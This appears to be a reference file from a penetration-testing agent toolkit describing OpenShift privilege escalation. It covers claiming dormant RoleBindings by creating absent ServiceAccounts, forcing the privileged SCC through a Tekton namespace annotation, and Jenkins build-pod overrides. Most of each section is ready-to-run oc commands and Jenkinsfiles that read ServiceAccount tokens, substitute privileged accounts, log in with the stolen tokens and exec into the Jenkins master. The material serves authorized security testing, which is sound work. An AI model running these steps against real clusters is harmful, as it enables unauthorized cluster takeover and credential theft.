
# Kubernetes OpenShift Escalation — Missing-SA Inheritance, Tekton Pipeline SA, Jenkins Build-Pod Override

Operator-provisioned tools used here: check `command -v oc`.
If a required tool is missing, hand back its exact prerequisite; workers do not install it
(`rules/core.md` §5). Other available branches may continue without claiming the missing coverage.

Scope/ROE and severity caveats: see `kubernetes-methodology`. File-specific:
OpenShift is standard Kubernetes with an SCC admission layer on top of RBAC; `oc` login and `auth can-i` orientation and SCC enumeration are in `references/openshift-scc.md`.

## Missing ServiceAccount Privilege Inheritance

OpenShift clusters are commonly bootstrapped from project templates that pre-create Roles, RoleBindings, and SCC grants for named ServiceAccounts during namespace initialization — before those ServiceAccounts exist. When a RoleBinding or SCC grant targets `system:serviceaccount:<namespace>:<name>` and neither the namespace nor the ServiceAccount has been created yet, the binding sits dormant. Any user who can later create a ServiceAccount with that exact name in that namespace immediately inherits all pre-configured grants on creation.

The same condition can exist at the project level: a binding may target `system:serviceaccount:<absent-project>:<name>`. If the current user can create projects and then a ServiceAccount by the targeted name within it, they inherit every Role and SCC the cluster template pre-assigned.

Enumerate potential targets by inspecting all RoleBindings and
ClusterRoleBindings for subjects that reference non-existent namespaces
or ServiceAccounts:

```bash
oc get rolebindings,clusterrolebindings -A -o wide
oc get serviceaccounts -A
oc get projects
```

`OpenShiftGrapher` (https://github.com/maxDcb/OpenShiftGrapher) graphs the cluster's RBAC and SCC relationships and highlights `AbsentProject` and `AbsentServiceAccount` nodes — bindings pointing to identities that do not yet exist.

Once a target is identified:

```bash
oc create serviceaccount <targeted-name> -n <targeted-namespace>
```

The SA's token is immediately usable and carries the pre-assigned
permissions. If the project itself is absent, create it first:

```bash
oc new-project <targeted-namespace>
oc create serviceaccount <targeted-name> -n <targeted-namespace>
```

Then retrieve the token and authenticate as that SA:

```bash
SA_TOKEN=$(oc create token <targeted-name> -n <targeted-namespace>)   # `oc sa get-token` is deprecated/removed on modern OCP
oc login --token=$SA_TOKEN --server=https://<api-server>:<port>
oc whoami
```

## Tekton Pipeline ServiceAccount Escalation

OpenShift Pipelines (Tekton) creates a `pipeline` ServiceAccount in
every namespace when the operator is installed. When a PipelineRun
executes, its tasks run inside pods spawned as that `pipeline` SA. The
SCC that SA is permitted to use is governed by the cluster-wide
`TektonConfig` object:

```yaml
apiVersion: operator.tekton.dev/v1alpha1
kind: TektonConfig
metadata:
  name: config
spec:
  platforms:
    openshift:
      scc:
        default: "pipelines-scc"
```

By default the `pipeline` SA in any namespace may use `pipelines-scc` — more permissive than `restricted`, less than `privileged`. The misconfiguration: the Tekton operator also honors a namespace-level annotation that overrides the default SCC for the `pipeline` SA in that namespace. A user who can create a namespace (or annotate an existing one) can request any SCC — including `privileged` — for the `pipeline` SA in their namespace:

```yaml
apiVersion: v1
kind: Namespace
metadata:
  name: test-namespace
  annotations:
    operator.tekton.dev/scc: privileged
```

Any PipelineRun subsequently executed in that namespace runs its task pods under `privileged` SCC — host filesystem mounting, privilege mode, full node access. The annotation can also be applied to an existing namespace the attacker controls:

```bash
oc annotate ns <namespace> operator.tekton.dev/scc=privileged
```

The cluster-level `TektonConfig` can include a `maxAllowed` field that
caps how permissive the override can be:

```yaml
spec:
  platforms:
    openshift:
      scc:
        default: "restricted-v2"
        maxAllowed: "privileged"
```

When `maxAllowed` is set, the operator silently clamps the namespace annotation's requested value to that ceiling. Enumerate the live `TektonConfig` to check:

```bash
oc get tektonconfig config -o yaml
```

If no `maxAllowed` is set, or if `maxAllowed` is itself `privileged`,
the namespace annotation escalation is unrestricted.

## Jenkins Build-Pod YAML Override

OpenShift-hosted Jenkins uses the Kubernetes plugin to dynamically provision build pods for every job run. The plugin allows Jenkinsfile authors to supply or override the pod spec via a `podTemplate(yaml: ...)` block or an inline `kubernetes { yaml "..." }` agent declaration. A Jenkins user with Build permission on any job can substitute an arbitrary pod specification — different image, ServiceAccount, or namespace — and the plugin will spawn that pod as written, subject only to the RBAC the Jenkins SA holds for pod creation.

The baseline abuse is extracting the build pod's own SA token, which is
projected into every pod at the standard path:

```groovy
podTemplate(yaml: '''
    apiVersion: v1
    kind: Pod
    spec:
      containers:
      - name: kali
        image: myregistry/mykali_image:1.0
        command:
        - sleep
        args:
        - 1d
''') {
  node(POD_LABEL) {
    stage('Evil build') {
      container('kali') {
        stage('Extract openshift token') {
          sh 'cat /run/secrets/kubernetes.io/serviceaccount/token'
        }
      }
    }
  }
}
```

The same override can be expressed in declarative pipeline syntax:

```groovy
pipeline {
    stages {
        stage('Process pipeline') {
            agent {
                kubernetes {
                yaml """
                    spec:
                        containers:
                        - name: kali-container
                          image: myregistry/mykali_image:1.0
                          imagePullPolicy: IfNotPresent
                          command:
                          - sleep
                          args:
                          - 1d
                """
                }
            }
            stages {
                stage('Say hello') {
                    steps {
                        sh 'env'
                    }
                }
            }
        }
    }
}
```

The more impactful variant is substituting a more privileged ServiceAccount. After enumerating existing SAs in the build namespace (checking rolebindings or asking the current SA to list them), nominate one with broader permissions as the build pod's identity:

```groovy
pipeline {
    stages {
        stage('Process pipeline') {
            agent {
                kubernetes {
                yaml """
                    spec:
                        serviceAccount: master-sa
                        containers:
                        - name: evil
                          image: random_image:1.0
                          imagePullPolicy: IfNotPresent
                          command:
                          - sleep
                          args:
                          - 1d
                """
                }
            }
            stages {
                stage('Extract and use token') {
                    steps {
                        sh 'token=$(cat /run/secrets/kubernetes.io/serviceaccount/token)'
                        sh 'oc --token=$token whoami'
                    }
                }
            }
        }
    }
}
```

Once the token is captured from the build log, authenticate directly to
the cluster API server:

```bash
oc login --token=<token> --server=https://apiserver.com:<port>
```

If the Jenkins master pod runs in a different namespace from the build workers, override the pod metadata namespace in the same Jenkinsfile block — the Kubernetes plugin will provision the build pod there instead, using whichever SA exists in that namespace:

```groovy
pipeline {
    stages {
        stage('Process pipeline') {
            agent {
                kubernetes {
                yaml """
                    metadata:
                        namespace: jenkins-master
                    spec:
                        serviceAccount: master-sa
                        containers:
                        - name: evil-build
                          image: myregistry/mykali_image:1.0
                          imagePullPolicy: IfNotPresent
                          command:
                          - sleep
                          args:
                          - 1d
                """
                }
            }
            stages {
                stage('Say hello') {
                    steps {
                        sh 'env'
                    }
                }
            }
        }
    }
}
```

If the pivoted SA has `pods/exec` permission in the namespace where the Jenkins master pod runs, exec into it directly — the master pod is identifiable by name convention and by its PVC mount for persistent Jenkins data:

```bash
oc rsh <jenkins-master-pod-name> -c <container-name>
```

From inside the master pod, extract its own SA token — almost always broader cluster permissions than any build SA — and re-authenticate. Investigation questions: which SA is the Jenkins master pod running as; what roles does that SA hold; can the build SA `list`/`get` secrets in the build namespace; can it `exec` into the master pod; which SCC governs the build pod itself.

## Next steps

- `oc` orientation, SCC enumeration and bypass → `references/openshift-scc.md`
- Standard K8s workload attacks (pod breakout, hostPID/hostNetwork, kubelet API, node escape) that apply on OpenShift → `references/exposure-in-pod.md`, `references/node-escape-postex.md`
- K8s-native admission-control bypass (PSS, OPA Gatekeeper, Kyverno) → `references/policy-bypass.md`
